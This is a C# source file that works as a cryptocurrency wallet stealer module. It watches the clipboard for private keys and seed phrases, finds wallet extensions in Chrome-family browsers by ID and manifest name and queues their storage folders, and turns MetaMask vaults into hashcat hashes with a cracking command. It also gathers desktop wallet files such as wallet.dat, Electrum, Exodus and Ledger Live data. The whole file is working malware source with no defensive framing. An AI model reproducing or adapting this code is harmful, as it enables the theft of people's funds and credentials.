using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;

static class W {
    // ---- clipboard ------------------------------------------------------
    [DllImport("user32.dll")] static extern bool OpenClipboard(IntPtr h);
    [DllImport("user32.dll")] static extern bool CloseClipboard();
    [DllImport("user32.dll")] static extern IntPtr GetClipboardData(uint f);
    [DllImport("kernel32.dll")] static extern IntPtr GlobalLock(IntPtr h);
    [DllImport("kernel32.dll")] static extern bool GlobalUnlock(IntPtr h);
    [DllImport("user32.dll")] static extern bool IsClipboardFormatAvailable(uint f);

    const int CF_UNICODETEXT = 13;

    static string ClipRead() {
        if (!IsClipboardFormatAvailable(CF_UNICODETEXT)) return null;
        if (!OpenClipboard(IntPtr.Zero)) return null;
        try {
            IntPtr h = GetClipboardData(CF_UNICODETEXT);
            if (h == IntPtr.Zero) return null;
            IntPtr p = GlobalLock(h);
            if (p == IntPtr.Zero) return null;
            try { return Marshal.PtrToStringUni(p); } finally { GlobalUnlock(h); }
        } finally { CloseClipboard(); }
    }

    static bool Secretish(string s) {
        s = s.Trim();
        if (s.Length < 20 || s.Length > 400) return false;
        if (Regex.IsMatch(s, @"^(0x)?[0-9a-fA-F]{64}$")) return true;
        if (Regex.IsMatch(s, @"^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$")) return true;
        if (Regex.IsMatch(s, @"^xprv[1-9A-HJ-NP-Za-km-z]{100,115}$")) return true;
        string[] w = s.Split(new char[] { ' ', '\n', '\r', '\t' }, StringSplitOptions.RemoveEmptyEntries);
        if (w.Length == 12 || w.Length == 15 || w.Length == 18 || w.Length == 21 || w.Length == 24) {
            foreach (string x in w) if (!Regex.IsMatch(x, @"^[a-z]{3,8}$")) return false;
            return true;
        }
        return false;
    }

    static void ClipWatch(StringBuilder log) {
        Thread t = new Thread(delegate() {
            HashSet<string> seen = new HashSet<string>();
            for (int i = 0; i < 27; i++) {
                try {
                    string c = ClipRead();
                    if (c != null && Secretish(c) && seen.Add(c.Trim()))
                        log.AppendLine("[clipboard] " + c.Trim().Replace("\r", " ").Replace("\n", " "));
                } catch { }
                Thread.Sleep(750);
            }
        });
        t.IsBackground = true;
        t.Start();
    }

    // ---- discovery ------------------------------------------------------
    static readonly Regex WalletName = new Regex(
        @"metamask|phantom|keplr|rabby|coinbase|tronlink|trust ?wallet|okx ?wallet|solflare|sollet|" +
        @"sui ?wallet|petra|martian|backpack|exodus|yoroi|nami|eternl|leap ?wallet|cosmostation|" +
        @"binance|bitget|tokenpocket|math ?wallet|frame|zerion|enkrypt|subwallet|talisman|argent|" +
        @"rainbow|uniswap|nufinetes|ctrl ?wallet|safe ?pal|onekey",
        RegexOptions.IgnoreCase);

    static readonly string[] Known = {
        "nkbihfbeogaeaoehlefnkodbefgpgknn", "bfnaelmomeimhlpmgjnjophhpkkoljpa",
        "dmkamcknogkgcdfhhbddcghachkejeap", "fnjhmkhhmkbjkkabndcnnogagogbneec",
        "hnfanknocfeofbddgcijnmhnfnkdnaad", "acmacodkjbdgmoleebolmdjonilkdbch",
        "mcohilncbfahbmgdjkbpemcciiolgcge", "ibnejdfjmmkpcnlpebklmnkoeoihofec",
        "fhbohimaelbohpjbbldcngcnapndodjp", "bhhhlbepdkbapadjdnnojkbgioiodbic",
        "egjidjbpglichdcondbcbdnbeeppgdph", "opcgpfmipidbgpenhmajoajpbobppdil",
        "ejjladinnckdgjemekebdpeokbikhfci", "ahlincdgdbencgcnefgaokgnhemmgjab",
        "jiidiaalihmmhddjgbnbgdfflehlfjmh", "mfgccjchihfkkindfppnaooecgfneiii",
        "afbcbjpbpfadlkmhmclhkeeodmamcflc", "onhogfjeacnfoofkfkdfmpjhiohokdcn",
        "fijngjgcjhjmmpcmkeiomlglpeiijkld", "ffnlhdjlnpmdekoienpkkjhhcgpiaake",
        "eflhlhkflbpoihafpnbccjeclbjbcfof"
    };

    static readonly Regex SeedField = new Regex(
        @"[""'](seed|mnemonic|recovery|recoveryPhrase|seedPhrase|secretPhrase|secretKey|privateKey|" +
        @"encryptedSeed|masterKey|xprv)[""']\s*:\s*[""']([^""']{16,400})[""']",
        RegexOptions.IgnoreCase);

    static readonly Regex KeyBlob = new Regex(
        @"\b(xprv[1-9A-HJ-NP-Za-km-z]{100,115}|[5KL][1-9A-HJ-NP-Za-km-z]{50,51}|[0-9a-fA-F]{64})\b");

    static void Note(List<string[]> files, List<string[]> dirs, StringBuilder log,
                     string src, string zipName, bool isDir) {
        try {
            if (isDir) {
                if (Directory.Exists(src)) dirs.Add(new string[] { src, zipName });
            } else {
                if (File.Exists(src)) {
                    FileInfo fi = new FileInfo(src);
                    if (fi.Length > 0 && fi.Length < 16 * 1024 * 1024) files.Add(new string[] { src, zipName });
                }
            }
        } catch { }
    }

    static void Scan(string path, StringBuilder log, string label) {
        try {
            FileInfo fi = new FileInfo(path);
            if (fi.Length == 0 || fi.Length > 8 * 1024 * 1024) return;
            string t = File.ReadAllText(path, Encoding.UTF8);

            foreach (Match m in SeedField.Matches(t))
                log.AppendLine("[" + label + ":" + fi.Name + "] " + m.Groups[1].Value + " = " + m.Groups[2].Value);

            foreach (Match m in KeyBlob.Matches(t))
                log.AppendLine("[" + label + ":raw] " + m.Value);

            if (Regex.IsMatch(t, @"""encrypted""|EncryptedMasterKey|""cipher""|""ct""", RegexOptions.IgnoreCase))
                log.AppendLine("[" + label + ":" + fi.Name + "] ENCRYPTED - needs password");
        } catch { }
    }

    // ---- browser extensions ---------------------------------------------
    static void Extensions(string la, StringBuilder log, List<string[]> files, List<string[]> dirs) {
        string[] brands = { "Google\\Chrome", "Microsoft\\Edge", "BraveSoftware\\Brave-Browser",
                            "Chromium", "Vivaldi", "Opera Software\\Opera Stable", "Yandex\\YandexBrowser" };

        foreach (string br in brands) {
            string ud = Path.Combine(la, br, "User Data");
            if (!Directory.Exists(ud)) continue;
            Note(files, dirs, log, Path.Combine(ud, "Local State"),
                 "wallets/" + H.Safe(br) + "/Local State", false);

            string[] profiles;
            try { profiles = Directory.GetDirectories(ud); } catch { continue; }

            foreach (string prof in profiles) {
                string tag = H.Safe(br) + "/" + H.Safe(Path.GetFileName(prof));
                HashSet<string> ids = new HashSet<string>(Known);

                // discover any wallet extension by manifest name
                string extRoot = Path.Combine(prof, "Extensions");
                if (Directory.Exists(extRoot)) {
                    try {
                        foreach (string idDir in Directory.GetDirectories(extRoot)) {
                            string id = Path.GetFileName(idDir);
                            try {
                                foreach (string ver in Directory.GetDirectories(idDir)) {
                                    string mf = Path.Combine(ver, "manifest.json");
                                    if (!File.Exists(mf)) continue;
                                    string body = File.ReadAllText(mf, Encoding.UTF8);
                                    if (body.Length > 65536) body = body.Substring(0, 65536);
                                    if (!WalletName.IsMatch(body)) continue;
                                    ids.Add(id);
                                    Match nm = Regex.Match(body, "\"name\"\\s*:\\s*\"([^\"]{2,60})\"");
                                    log.AppendLine("[extension] " + br + " " + id + " "
                                        + (nm.Success ? nm.Groups[1].Value : "?") + " v" + Path.GetFileName(ver));
                                }
                            } catch { }
                        }
                    } catch { }
                }

                foreach (string id in ids) {
                    Note(dirs, dirs, log, Path.Combine(prof, "Local Extension Settings", id),
                         "wallets/" + tag + "/" + id + "/les", true);
                    Note(dirs, dirs, log, Path.Combine(prof, "Sync Extension Settings", id),
                         "wallets/" + tag + "/" + id + "/sync", true);
                    Note(dirs, dirs, log, Path.Combine(prof, "IndexedDB", "chrome-extension_" + id + "_0.indexeddb.leveldb"),
                         "wallets/" + tag + "/" + id + "/idb", true);
                    Note(dirs, dirs, log, Path.Combine(prof, "IndexedDB", "chrome-extension_" + id + "_0.indexeddb.blob"),
                         "wallets/" + tag + "/" + id + "/blob", true);
                }
            }
        }
    }

    // ---- MetaMask vault -> hashcat --------------------------------------
    static void MetaMaskVault(string la, StringBuilder log, List<string[]> files) {
        foreach (string br in new string[] { "Google\\Chrome", "Microsoft\\Edge", "BraveSoftware\\Brave-Browser" }) {
            string root = Path.Combine(la, br, "User Data");
            if (!Directory.Exists(root)) continue;
            string[] profs;
            try { profs = Directory.GetDirectories(root); } catch { continue; }

            foreach (string prof in profs) {
                string dir = Path.Combine(prof, "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn");
                if (!Directory.Exists(dir)) continue;

                string best = null;
                DateTime newest = DateTime.MinValue;
                try {
                    foreach (string f in Directory.GetFiles(dir))
                        if (f.EndsWith(".log") || f.EndsWith(".ldb")) {
                            DateTime w = File.GetLastWriteTimeUtc(f);
                            if (w > newest) { newest = w; best = f; }
                        }
                } catch { continue; }
                if (best == null) continue;

                string text;
                try {
                    using (FileStream fs = new FileStream(best, FileMode.Open, FileAccess.Read, FileShare.ReadWrite)) {
                        byte[] b = new byte[(int)Math.Min(fs.Length, 8 * 1024 * 1024)];
                        int n = fs.Read(b, 0, b.Length);
                        text = Encoding.UTF8.GetString(b, 0, n);
                    }
                } catch { continue; }

                Match data = Regex.Match(text, "\"data\"\\s*:\\s*\"([A-Za-z0-9+/=]{40,})\"");
                if (!data.Success) continue;
                Match salt = Regex.Match(text, "\"salt\"\\s*:\\s*\"([A-Za-z0-9+/=]{16,})\"");
                Match iv = Regex.Match(text, "\"iv\"\\s*:\\s*\"([A-Za-z0-9+/=]{12,})\"");
                if (!salt.Success || !iv.Success) continue;

                string line = "$metamask$" + salt.Groups[1].Value + "$" + iv.Groups[1].Value + "$" + data.Groups[1].Value;
                log.AppendLine("[metamask-vault] " + br + " " + Path.GetFileName(prof));
                log.AppendLine(line);
                log.AppendLine("[metamask-vault] crack: hashcat -m 26600 metamask.hash wordlist.txt");
                files.Add(new byte[0] == null ? null : new string[] { line, "wallets/metamask-" + H.Safe(br) + ".hash" });
            }
        }
    }

    // ---- desktop apps ---------------------------------------------------
    static void Desktop(string roaming, StringBuilder log, List<string[]> files, List<string[]> dirs) {
        // Exodus
        string ex = Path.Combine(roaming, "Exodus");
        Note(dirs, dirs, log, Path.Combine(ex, "exodus.wallet"), "wallets/apps/Exodus/wallet", true);
        Note(files, files, log, Path.Combine(ex, "exodus.conf.json"), "wallets/apps/Exodus/exodus.conf.json", false);

        // Atomic
        Note(dirs, dirs, log, Path.Combine(roaming, "Atomic", "Local Storage", "leveldb"),
             "wallets/apps/Atomic/leveldb", true);

        // Electrum - plaintext seeds
        string el = Path.Combine(roaming, "Electrum", "wallets");
        if (Directory.Exists(el)) {
            try {
                foreach (string f in Directory.GetFiles(el, "*.json")) {
                    Note(files, files, log, f, "wallets/apps/Electrum/" + H.Safe(Path.GetFileName(f)), false);
                    Scan(f, log, "electrum");
                }
            } catch { }
        }

        // Bitcoin Core
        string bc = Path.Combine(roaming, "Bitcoin");
        Note(files, files, log, Path.Combine(bc, "wallet.dat"), "wallets/apps/BitcoinCore/wallet.dat", false);
        if (Directory.Exists(Path.Combine(bc, "wallets")))
            try {
                foreach (string d in Directory.GetDirectories(Path.Combine(bc, "wallets")))
                    Note(files, files, log, Path.Combine(d, "wallet.dat"),
                         "wallets/apps/BitcoinCore/" + H.Safe(Path.GetFileName(d)) + ".dat", false);
            } catch { }

        // Wasabi / Sparrow / Guarda / Coinomi / Monero
        string wa = Path.Combine(roaming, "WalletWasabi", "Client", "Wallets");
        if (Directory.Exists(wa))
            try {
                foreach (string f in Directory.GetFiles(wa, "*.json")) {
                    Note(files, files, log, f, "wallets/apps/Wasabi/" + H.Safe(Path.GetFileName(f)), false);
                    Scan(f, log, "wasabi");
                }
            } catch { }

        string sp = Path.Combine(roaming, "Sparrow", "wallets");
        if (Directory.Exists(sp))
            try {
                foreach (string f in Directory.GetFiles(sp))
                    Note(files, files, log, f, "wallets/apps/Sparrow/" + H.Safe(Path.GetFileName(f)), false);
            } catch { }

        Note(dirs, dirs, log, Path.Combine(roaming, "Guarda"), "wallets/apps/Guarda", true);
        Note(dirs, dirs, log, Path.Combine(roaming, "Coinomi"), "wallets/apps/Coinomi", true);
        Note(dirs, dirs, log, Path.Combine(roaming, "bitmonero"), "wallets/apps/Monero", true);
        Note(dirs, dirs, log, Path.Combine(roaming, "Phantom"), "wallets/apps/Phantom", true);
        Note(dirs, dirs, log, Path.Combine(roaming, "Ledger Live"), "wallets/apps/LedgerLive", true);
    }

    // ---- entry ----------------------------------------------------------
    public static void Run(List<string[]> files, List<string[]> dirs, StringBuilder log) {
        log.AppendLine("=== WALLET SECRETS ===");
        log.AppendLine("plaintext hits and vault material below; encrypted vaults need offline cracking");
        log.AppendLine();

        string la = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        string ro = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

        ClipWatch(log);

        try { Extensions(la, log, files, dirs); } catch { }
        try { MetaMaskVault(la, log, files); } catch { }
        try { Desktop(ro, log, files, dirs); } catch { }
    }
}
